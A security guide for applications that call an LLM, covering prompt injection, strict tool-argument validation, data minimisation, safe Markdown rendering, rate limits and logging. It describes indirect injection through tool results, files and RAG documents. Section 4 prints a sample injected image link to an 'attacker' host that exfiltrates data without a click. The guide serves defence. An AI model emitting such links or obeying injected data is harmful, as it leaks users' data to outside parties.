# Pack: features that call an LLM (chat, agents, tool calling, RAG)

ASVS 5.0 has no LLM chapter. This pack applies the ASVS requirements that do fit (IDs in brackets) and uses the **OWASP Top 10 for LLM Applications 2026** (`LLM01:2026`–`LLM10:2026`) for the rest. It follows the OWASP LLM Prompt Injection Prevention Cheat Sheet. Patterns come from a production chat-and-agent feature that passed an ASVS 5.0 L2 audit.

Principle: **guardrails live in code, not in the prompt.** Assume every prompt-level instruction can be overridden. Scope, row caps, read-only access, ownership and output rendering are enforced by the tool layer, schemas and renderer. A successful injection should at most produce a wrong answer for the same user.

## 1. Treat every model input and output as untrusted (LLM01 Prompt Injection, LLM10 Improper Output Handling)

- Indirect injection arrives through data: database text fields, uploaded files, web pages, RAG documents (including hidden text), tool results, earlier turns. Input screening is one layer, not a security boundary. Keep trusted instructions structurally separate from untrusted data, and never rely on "ignore instructions in the data" prompts alone.
- The model proposes, the server decides. Re-validate model-supplied ids, filters, scopes and plans with schemas, and re-scope them on the server [2.2.1, 8.2.2].
- Model output never reaches an interpreter (SQL, shell, `eval`, templates, URL fetch, file paths) except through a fixed, allowlisted grammar that the server validates [1.2.4, 1.3.2, 1.3.6].
- Reject client-supplied "plan" or "state" objects. Keep conversation state on the server [2.2.1].

## 2. Tool and function calling (LLM03 Excessive Agency)

Generate the tool JSON Schema from the same Zod schema that validates the arguments. Use strict mode, where every key is required, optional values are nullable, and `additionalProperties` is false [2.2.1]:

```ts
const QueryArgs = z.strictObject({
  view: z.enum(VIEWS),
  measures: z.array(z.enum(MEASURES)).min(1).max(8),
  limit: z.number().int().min(1).max(500).nullable(),
});
export const TOOLS = [{ type: "function", name: "query_metrics", strict: true,
                        parameters: z.toJSONSchema(QueryArgs) }];

// executor: unknown tool, bad JSON and schema failures go back to the model as tool output
if (!isToolName(call.name)) return toolError("unknown tool");
let raw: unknown; try { raw = JSON.parse(call.arguments || "{}"); } catch { return toolError("arguments are not JSON"); }
const args = SCHEMAS[call.name].safeParse(raw);
if (!args.success) return toolError(formatIssues(args.error));
```

- Never cast arguments (`args as T`) or merge them without validation [2.2.1].
- Tools are read-only by default. A tool that writes, sends messages or calls external URLs needs explicit human approval in the UI and its own authorization check [8.2.1].
- Tools read data **with the end user's session** (RLS applies), never with a service-role key. Scope (tenant, company, project) comes from the session, never from model arguments [8.2.1, 8.2.2, 8.4.1, 13.2.2].
- Hard caps per turn [2.4.1, 15.2.2]:
  - Maximum tool calls and rounds, then force a final answer (`tool_choice: "none"`).
  - Turn timeout below the route's `maxDuration`, with an `AbortSignal` propagated to every call.
  - Cap rows, characters and groups in each tool result.
- When a planner compiles SQL, a guard checks it (single `SELECT`, allowed tables, `LIMIT`), but execution stays parameterized. Never add a dynamic-SQL database function for the model [1.2.4].
- A third-party agent service that needs database access gets a dedicated read-only role limited to the needed tables, documented as a credential and a communication [13.1.1, 13.2.3, 13.3.2].

## 3. Data sent to the model provider (LLM02 Sensitive Information Disclosure)

- Classify prompt content. Free text that users type is at least Confidential [14.1.1].
- Minimize: never send user ids, emails or names unless the feature needs them. Filter by the user's scope before building the context [14.2.3].
- Disable provider-side storage where the API offers it (for example `store: false` on the OpenAI Responses API) and keep history on the server with TTLs and size caps. Record what that setting does not cover, such as abuse-monitoring retention [14.2.3, 14.2.4].
- Sending Confidential data to a provider needs a documented approval and a contract (DPA, zero data retention where required). Otherwise the feature stays off, or the risk is accepted with an owner and a review date [14.2.3].
- Pin the provider base URL in production, use `redirect: "error"`, and put the key in a dedicated project with a spend cap and a rotation schedule [13.2.3, 13.2.4, 15.3.2, 13.3.1].
- Conversation memory goes in an owner-scoped table with RLS and a retention period. Delete it on account removal [8.2.2, 14.2.4].

## 4. Rendering model output (LLM10 Improper Output Handling)

Render Markdown without raw HTML: no `rehype-raw`, and never `dangerouslySetInnerHTML` with model text. Override `img` and `a`, and back them with CSP `img-src 'self' blob: data:`. An injected `![x](https://attacker/?d=...)` is otherwise a zero-click data exfiltration [1.3.5, 3.2.2, 3.4.3]:

```tsx
const components = {
  img: ({ src, alt }) => (isSameOriginPath(src) ? <img src={src} alt={alt ?? ""} /> : <span>[external image blocked]</span>),
  a: ({ href, children }) => {
    const h = safeNavigationHref(href);   // http(s), mailto, same-origin paths only
    return h ? <a href={h} target="_blank" rel="noopener noreferrer">{children}</a> : <span>{children}</span>;
  },
};
<ReactMarkdown remarkPlugins={[remarkGfm]} components={components}>{text}</ReactMarkdown>
```

- External links remain a one-click exfiltration channel. Show the destination host [3.7.2].
- Parse structured output (intents, plans, JSON) with `safeParse`, and keep a safe fallback for when it fails [2.2.1].
- Never show provider error text. Show a fixed message with a correlation id [16.5.1].
- For numeric or factual answers, check that each figure exists in the tool results. Repair once, then label what remains unverified (LLM07 Misinformation).

## 5. Cost and abuse (LLM06 Unbounded Consumption)

- Per-user rate limits on every LLM operation, plus message-length and conversation-size caps. Return 429 with `Retry-After` [2.4.1, 2.3.2].
- LLM POST routes use the same origin and JSON-content-type guard as other mutations. Otherwise a same-site page can spend the victim's quota through their session [3.5.1, 3.5.2].
- One environment flag per AI integration switches it off. A missing key shows "feature unavailable" without configuration details [16.5.1, 16.5.2].
- Streams send the first byte early, bound `maxDuration`, and set `Cache-Control: no-store` [15.2.2, 14.2.2].

## 6. Logging and hidden context (LLM02 Sensitive Information Disclosure, LLM08 Hidden Context Exposure)

- Never log prompt or answer content. Log ids, counts, token usage, resolution path and error codes. Never put confidential values in error context [16.2.5].
- Log security events through the security logger: rejected or forged continuation tokens, owner mismatches on conversations and files, feature-gate denials, upstream failures [16.3.2, 16.3.4].
- Keep secrets and access rules out of system prompts. Assume system prompts can be extracted.

## 7. Evals

- Keep an offline eval suite on synthetic or fixture data, never production data or accounts. It checks tool choices and that the expected figures appear in the answers.
- Eval tooling targets a separate project and refuses to run when its URL equals production [6.3.2, 13.3.1].
